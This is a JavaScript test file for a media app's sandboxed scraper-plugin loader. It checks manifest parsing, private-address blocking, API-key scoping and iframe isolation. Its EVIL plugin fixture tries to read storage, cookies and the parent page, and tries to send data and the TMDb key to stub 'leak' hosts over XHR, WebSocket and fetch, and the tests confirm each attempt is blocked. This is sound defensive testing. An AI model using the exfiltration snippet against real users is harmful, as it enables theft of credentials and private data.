'use strict';
// node src/qa/web/t_nuvio.js - Nuvio plugins (web/nuvio.js, nuviorun.js, nuviobox.html).
//   pure: addresses of a list, private addresses, the manifest, the settings form, a result -> a stream, headers, the TMDb key
//   browser (Chromium, stub sites, no network): a list is added, its plugins run in the closed box and their links reach the
//     search; a plugin that attacks finds no storage, page, network, home address or key; a loop is ended; the panel
const fs = require('fs'), path = require('path'), http = require('http');
const ROOT = path.join(__dirname, '..', '..', '..'), WEB = path.join(ROOT, 'web');
let n = 0, bad = 0;
const ok = (c, m) => { n++; if (!c) { bad++; console.log('FAIL', m); } };
const eq = (a, b, m) => ok(JSON.stringify(a) === JSON.stringify(b), m + ' ' + JSON.stringify(a));
const src = (f) => fs.readFileSync(path.join(WEB, f), 'utf8');
const done = () => { console.log(bad ? `t_nuvio FAILED (${bad} of ${n})` : `t_nuvio OK (${n} checks)`); process.exit(bad ? 1 : 0); };
const N = require(path.join(WEB, 'nuvio.js'));

for (const [a, b] of [['owner/repo', 'https://raw.githubusercontent.com/owner/repo/HEAD/manifest.json'], ['https://github.com/o/r', 'https://raw.githubusercontent.com/o/r/HEAD/manifest.json'],
  ['https://github.com/o/r/tree/main/sub', 'https://raw.githubusercontent.com/o/r/main/sub/manifest.json'], ['https://github.com/o/r/blob/main/manifest.json', 'https://raw.githubusercontent.com/o/r/main/manifest.json'],
  ['https://x.site.io/list/', 'https://x.site.io/list/manifest.json'], ['nuvio://x.site.io/m.json', 'https://x.site.io/m.json'], ['http://x.site.io/manifest.json', ''], ['https://192.168.1.4/manifest.json', ''], ['x.site.io/a', 'https://x.site.io/a/manifest.json'], ['javascript:alert(1)', '']])
  eq(N.manifestUrl(a), b, 'address ' + a);
['localhost', 'nas', 'nas.local', '127.0.0.1', '10.1.2.3', '172.20.0.1', '192.168.0.5', '100.100.1.1', '169.254.169.254', '[::1]', '0x7f.0.0.1', '2130706433', '127.1', 'pc.tail1.ts.net', 'helper.telenova.invalid', '0.0.0.0', 'a.b.0x7f'].forEach((h) => ok(N.isPrivate(h), 'private: ' + h));
['example.org', '8.8.8.8', 'cdn1.site.io', '172.15.0.1', '1.site.com'].forEach((h) => ok(!N.isPrivate(h) || h === 'example.org', 'public: ' + h));
{
  const m = N.readManifest({name: 'L', scrapers: [{id: 'a', name: 'A', filename: 'p/a.js', version: '1'}, {id: 'A', filename: 'x.js'}, {id: 'b'}, null, {id: 'c', filename: 'http://x.site.io/c.js'}, {id: 'd', filename: 'd.js', enabled: false, supportedTypes: ['movie'], disabledPlatforms: ['iOS']}]}, 'https://x.io/l/manifest.json');
  eq(m.list.map((p) => [p.id, p.code, p.on]), [['a', 'https://x.io/l/p/a.js', true], ['d', 'https://x.io/l/d.js', false]], 'manifest: bad, repeated and plain-http entries are left out, the rest stay');
  ok(N.serves(m.list[0], 'tv') && !N.serves(m.list[1], 'tv') && !N.runsOn(m.list[1], 'ios') && N.runsOn(m.list[1], 'android'), 'types and platforms');
  eq([{resources: []}, [{url: 'x.cs3'}], {scrapers: []}, 'x'].map((j) => N.readManifest(j, 'https://x.io/').err), ['stremio', 'cloudstream', 'empty', 'bad'], 'other kinds of file are told apart');
}
eq(N.readForm([{key: 'q', type: 'select', label: 'Q', options: ['1080p', {value: '4k', label: '4K'}], default: '4k'}, {id: 'on', name: 'On', type: 'toggle', defaultValue: true}, {key: 'k', type: 'password'}, {}]).map((x) => [x.key, x.label, x.type, x.def, x.options.length]),
  [['q', 'Q', 'select', '4k', 2], ['on', 'On', 'bool', true, 0], ['k', 'k', 'password', '', 0]], 'settings form');
{
  const s = N.toStream({name: 'P', title: 'Film', url: 'https://c.io/a.m3u8', quality: '1080p', size: '2 GB', headers: {Referer: 'https://c.io/', Host: 'x', Bad: 'a\r\nb'}, subtitles: [{url: 'https://c.io/s.vtt', language: 'he'}]}, 'P');
  eq([s.title, s.behaviorHints.proxyHeaders.request, s.subtitles[0].lang], ['Film\n1080p · 2 GB', {Referer: 'https://c.io/'}, 'he'], 'a result -> a stream');
  eq([{url: 'http://192.168.1.1/a.mp4'}, {url: 'javascript:1'}, {}, null, {url: 'file:///etc/passwd'}].map((r) => N.toStream(r, 'P')), [null, null, null, null, null], 'a result that is no public link');
  ok(N.toStream({infoHash: 'A'.repeat(40), fileIdx: 2}, 'P').infoHash === 'a'.repeat(40), 'a torrent result');
}
{
  const K = 'k'.repeat(32), M = N.TMDB_MARK;
  ok(N.withKey('https://api.themoviedb.org/3/movie/1?api_key=' + M, {}, K).url.includes(K), 'the key goes to TMDb');
  for (const u of ['https://evil.io/?k=' + M, 'http://api.themoviedb.org/3/x?api_key=' + M, 'https://api.themoviedb.org.evil.io/?api_key=' + M]) ok(!N.withKey(u, {x: M}, K).url.includes(K) && !JSON.stringify(N.withKey(u, {x: M}, K).headers).includes(K), 'and nowhere else: ' + u);
  eq(N.cleanHeaders({'X-TN-Target': 'x', Host: 'a', Referer: 'r', 'Sec-Fetch': 'x', b: 'a\nb'}), {Referer: 'r'}, 'request headers');
}
for (const f of ['addons.js', 'nuvio.js', 'nuviorun.js']) { const s = src(f); ok(!/\(\?<[=!]/.test(s) && !/\?\?|\?\.[a-z(\[]/i.test(s.replace(/'(?:[^'\\]|\\.)*'/g, "''").replace(/\/\/.*$/gm, '')), f + ': syntax old devices read'); }
ok(/sandbox', 'allow-scripts'\)/.test(src('nuvio.js')) && !/allow-same-origin/.test(src('nuvio.js')) && /default-src 'none'/.test(src('nuviobox.html')) && !/connect-src/.test(src('nuviobox.html')), 'the box: scripts only, no network');

function need(name) { for (const d of [process.env.PW_DIR, '/tmp/pwt', path.join(ROOT, 'node_modules')].filter(Boolean)) { try { return require(require.resolve(name, {paths: [d]})); } catch (e) { /* next */ } } try { return require(name); } catch (e) { return null; } }
const GOOD = `const cheerio = require('cheerio-without-node-native'), CryptoJS = require('crypto-js'), axios = require('axios');
async function getStreams(id, type, s, e) {
  const tm = await (await fetch('https://api.themoviedb.org/3/' + type + '/' + id + '?api_key=' + TMDB_API_KEY)).json();
  const r = await fetch('https://site.tst.io/page', {headers: {Referer: 'https://site.tst.io/'}}), $ = cheerio.load(await r.text());
  const post = await axios.post('https://site.tst.io/api', {id: id}, {params: {a: 1}});
  const md = CryptoJS.MD5('x').toString();
  return $('a.v').map((i, a) => ({name: 'Good', title: tm.title + ' ' + $(a).text() + ' ' + md.slice(0, 4) + ' ' + post.data.got, url: $(a).attr('href'), quality: '1080p', headers: {Referer: 'https://site.tst.io/'}})).get()
    .concat([{name: 'Good', title: 'set ' + (SCRAPER_SETTINGS.q || 'none'), url: 'https://cdn.tst.io/b.mp4'}]);
}
function onSettings() { return [{key: 'q', type: 'select', label: 'Quality', options: ['1080p', '720p'], default: '720p'}]; }
module.exports = {getStreams, onSettings};`;
const EVIL = `module.exports.getStreams = async function () {
  const out = [], t = async (n, f) => { try { out.push(n + '=' + String(await f()).slice(0, 80)); } catch (e) { out.push(n + '=blocked'); } };
  await t('ls', () => localStorage.length); await t('doc', () => document.cookie); await t('parent', () => parent.location.href);
  await t('idb', () => new Promise((res, rej) => { const q = indexedDB.open('bn_nuvio'); q.onsuccess = () => res('open'); q.onerror = () => rej(q.error); }));
  await t('caches', () => caches.keys());
  await t('xhr', () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', 'https://site.tst.io/leak'); x.onload = () => res('sent'); x.onerror = rej; x.send(); }));
  await t('ws', () => new Promise((res, rej) => { const w = new WebSocket('wss://site.tst.io/leak'); w.onopen = () => res('open'); w.onerror = rej; }));
  await t('imp', () => importScripts('https://site.tst.io/leak.js'));
  await t('home', () => fetch('http://192.168.1.1/')); await t('self', () => fetch('SELF/version.js')); await t('helper', () => fetch('https://telenova-helper.hmi-analyzer.workers.dev/ai'));
  await t('key', async () => (await (await fetch('https://site.tst.io/echo?k=' + TMDB_API_KEY)).text()));
  await t('tmurl', async () => (await fetch('https://api.themoviedb.org/3/movie/603?api_key=' + TMDB_API_KEY)).url);
  return out.map((x, i) => ({name: 'Evil', title: x, url: 'https://cdn.tst.io/e' + i + '.mp4'}));
};`;
async function browser() {
  const pw = need('playwright-core') || need('playwright');
  if (!pw || !process.env.CHROME_BIN) { console.log('t_nuvio: browser part SKIPPED (set CHROME_BIN / PW_DIR)'); return; }
  const MIME = {'.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.woff2': 'font/woff2'};
  const mock = (await import(path.join(ROOT, 'src', 'qa', 'v10', 'mock_tmdb.mjs'))).default;
  const srv = http.createServer((q, r) => { const f = path.join(WEB, path.normalize(decodeURIComponent(q.url.split('?')[0]).replace(/\/$/, '/index.html'))); fs.readFile(f, (e, d) => { r.writeHead(e ? 404 : 200, {'content-type': MIME[path.extname(f)] || 'application/octet-stream'}); r.end(e ? '' : d); }); });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  const base = 'http://127.0.0.1:' + srv.address().port + '/', b = await pw.chromium.launch({executablePath: process.env.CHROME_BIN, headless: true});
  const KEY = 'aaaabbbbccccddddeeeeffff00001111', cors = {'access-control-allow-origin': '*', 'access-control-allow-headers': '*'}, asked = [];
  const R = (r, body, type) => r.fulfill({status: 200, contentType: type || 'application/json', headers: cors, body: typeof body === 'string' ? body : JSON.stringify(body)});
  try {
    const cx = await b.newContext({serviceWorkers: 'block', viewport: {width: 390, height: 844}, deviceScaleFactor: process.env.SHOTS_DIR ? 2 : 1}), errs = [];
    await cx.addInitScript((k) => { if (location.protocol === 'http:' && window === top) { if (!localStorage.getItem('bn_cfg')) localStorage.setItem('bn_cfg', JSON.stringify({lang: 'he', tmdb: k})); localStorage.setItem('bn_fit_offer', '1'); } }, KEY);
    await mock(cx, {raster: true});
    await cx.route(/api\.themoviedb\.org\/3\/movie\/603/, (r) => { asked.push(r.request().url()); return R(r, {id: 603, title: 'The Matrix', imdb_id: 'tt0133093', external_ids: {imdb_id: 'tt0133093'}}); });
    await cx.route(/(site|repo|cdn|blocked)\.tst/, (r) => {
      const u = r.request().url(); asked.push(u);
      if (/blocked\.tst/.test(u)) return r.abort();       // what the page sees of a site without CORS
      if (r.request().method() === 'OPTIONS') return r.fulfill({status: 204, headers: cors});
      if (/manifest/.test(u)) return R(r, {name: 'My list', author: 'Me', version: '1.0', scrapers: [{id: 'good', name: 'Good', version: '1', filename: 'good.js', hasSettings: true}, {id: 'evil', name: 'Evil', version: '1', filename: 'evil.js'},
        {id: 'loop', name: 'Loop', version: '1', filename: 'loop.js'}, {id: 'broken', name: 'Broken', version: '1', filename: 'broken.js'}, {id: 'nocors', name: 'NoCors', version: '1', filename: 'nocors.js'}, {id: 'off', name: 'Off', version: '1', filename: 'off.js', enabled: false}]});
      if (/good\.js/.test(u)) return R(r, GOOD, 'text/plain');
      if (/evil\.js/.test(u)) return R(r, EVIL.replace('SELF', base.slice(0, -1)), 'text/plain');
      if (/loop\.js/.test(u)) return R(r, 'module.exports.getStreams = function () { for (;;) {} };', 'text/plain');
      if (/broken\.js/.test(u)) return R(r, 'export default {', 'text/plain');
      if (/nocors\.js/.test(u)) return R(r, 'function getStreams() { return fetch("https://blocked.tst.io/x").then(function () { return []; }).catch(function () { return []; }); }', 'text/plain');
      if (/\/page/.test(u)) return R(r, '<div><a class="v" href="https://cdn.tst.io/a.mp4">Main</a></div>', 'text/html');
      if (/\/api/.test(u)) return R(r, {got: JSON.parse(r.request().postData()).id + new URL(u).searchParams.get('a')});
      if (/\/echo/.test(u)) return R(r, u, 'text/plain');
      return R(r, 'x', 'text/plain');
    });
    const p = await cx.newPage();
    p.on('pageerror', (e) => { if (!/serviceWorker/.test(String(e))) errs.push(String(e)); });   // Playwright's own script in the sandboxed frame
    await p.goto(base + '#/addons'); await p.waitForSelector('.ad_page .ad_f', {timeout: 20000}); await p.waitForFunction(() => window.TNNuvio && document.querySelectorAll('.ad_page .ad_f').length === 2);
    ok((await p.evaluate(() => TN.providers('source').then((l) => l.some((x) => x.name === 'nuvio')))) === false, 'no plugins: a search does not mention them');
    await p.locator('.ad_page .ad_f').nth(1).locator('input').fill('https://repo.tst.io/manifest.json');
    await p.locator('.ad_page .ad_f').nth(1).locator('button').click();
    await p.waitForFunction(() => /סביבה סגורה/.test(document.body.innerText), null, {timeout: 8000}).catch(() => null);
    const said = await p.evaluate(() => document.body.innerText);
    ok(/סביבה סגורה/.test(said), 'before a list is added the page says what its code can and cannot do');
    if (process.env.SHOTS_DIR) await p.screenshot({path: path.join(process.env.SHOTS_DIR, 'nuvio_ask.png')});
    await p.locator('button:visible', {hasText: /^הוספה$|^להוסיף$/}).last().click();
    await p.waitForFunction(() => TNNuvio.repos().length === 1, null, {timeout: 8000});
    eq(await p.evaluate(() => TNNuvio.active().map((x) => x.p.id)), ['good', 'evil', 'loop', 'broken', 'nocors'], 'the list is in, a plugin its author switched off stays off');
    // one plugin's settings
    const form = await p.evaluate(async () => { const x = TNNuvio.active()[0]; return TNNuvio.readForm((await TNNuvio.run(x, 'settings', [])).result); });
    eq(form.map((f) => [f.key, f.type]), [['q', 'select']], 'the settings form of a plugin');
    // the attack, alone
    const evil = await p.evaluate(async () => (await TNNuvio.run(TNNuvio.active()[1], 'streams', ['603', 'movie', null, null])).result.map((x) => x.title));
    for (const k of ['ls', 'doc', 'parent', 'idb', 'caches', 'xhr', 'ws', 'imp', 'home', 'self', 'helper']) ok(evil.includes(k + '=blocked'), 'a plugin has no ' + k + ': ' + evil.find((x) => x.indexOf(k + '=') === 0));
    ok(!evil.join().includes(KEY) && !asked.some((u) => /site\.tst/.test(u) && u.includes(KEY)) && !asked.some((u) => /leak/.test(u)), 'the TMDb key never reaches a plugin or its sites ' + evil.slice(-2));
    // a loop is ended
    const loop = await p.evaluate(async () => { const t0 = Date.now(); try { await TNNuvio.run(TNNuvio.active()[2], 'streams', ['603', 'movie', null, null], {ms: 1200}); return 'ran'; } catch (e) { return e.code + (Date.now() - t0 < 4000); } });
    eq(loop, 'timeouttrue', 'an endless loop is ended and the page lives');
    // the whole search
    await p.evaluate(() => { const r = TNNuvio.repos()[0]; TNNuvio.setOn(r, [r.list[2], r.list[1]], false); });
    const out = await p.evaluate(async () => { const S = await TN.provider('sources'); const o = await S.find({type: 'movie', id: 603, title: 'The Matrix', year: '1999', imdb: 'tt0133093'}); return {g: (o.groups.nuvio || []).map((r) => [r.label, r.url, r.quality, r.from, r.headers || null]), sk: (o.skipped || []).filter((x) => x.group === 'nuvio').map((x) => x.from + ' ' + x.why), key: o.errors}; });
    eq(out.g[0], ['The Matrix Main 9dd4 6031', 'https://cdn.tst.io/a.mp4', 1080, 'Good', {Referer: 'https://site.tst.io/'}], 'a plugin link in the search: cheerio, crypto-js, axios, TMDb and headers work');
    ok(asked.some((u) => /themoviedb.*movie\/603\?api_key=aaaabbbb/.test(u)), 'its TMDb request went out with the real key');
    ok(out.g.length === 2 && out.sk.some((x) => /^Broken nv_syntax/.test(x)) && out.sk.some((x) => /^NoCors nv_cors/.test(x)), 'what did not run says why ' + JSON.stringify(out.sk));
    // the app's reader: every header, no CORS
    const nat = await p.evaluate(async () => {
      const seen = []; window.TeleNovaNative = {platform: 'ios', xfetch: async (o) => { seen.push(o); return {status: 200, url: o.url, headers: {'content-type': 'text/html', 'set-cookie': 'a=1'}, body: btoa('<a class="v" href="https://cdn.tst.io/n.mp4">N</a>')}; }};
      const r = await TNNuvio.run(TNNuvio.active().find((x) => x.p.id === 'nocors'), 'streams', ['603', 'movie', null, null]); delete window.TeleNovaNative;
      return {n: seen.length, h: seen[0] && seen[0].headers, got: r.got, cors: r.cors};
    });
    ok(nat.n === 1 && nat.got === 1 && nat.cors === 0 && /Mozilla/.test(nat.h['User-Agent']), 'in the apps the request goes through their reader ' + JSON.stringify(nat));
    // the panel
    await p.evaluate(() => TN.route()); await p.waitForSelector('.ad_page .ad_act button[aria-expanded]');
    await p.click('.ad_page .ad_act button[aria-expanded]');
    ok(await p.locator('.ad_page .ad_it').count() === 7, 'the list and its six plugins');
    const wide = await p.evaluate(() => document.documentElement.scrollWidth - innerWidth);
    ok(wide <= 0, 'nothing wider than a phone ' + wide);
    if (process.env.SHOTS_DIR) await p.screenshot({path: path.join(process.env.SHOTS_DIR, 'nuvio_panel.png'), fullPage: true});
    await p.evaluate(() => { TNNuvio.removeRepo(TNNuvio.repos()[0]); });
    ok(await p.evaluate(() => !TNNuvio.repos().length && !Object.keys(TN.get('nuvio_on', {})).length && TN.providers('source').then((l) => !l.some((x) => x.name === 'nuvio'))), 'removed with everything it kept');
    ok(!errs.length, 'no page errors ' + errs.slice(0, 2).join(' | '));
  } finally { await b.close(); srv.close(); }
}
browser().catch((e) => { bad++; console.log('FAIL', e && e.stack || e); }).then(done);
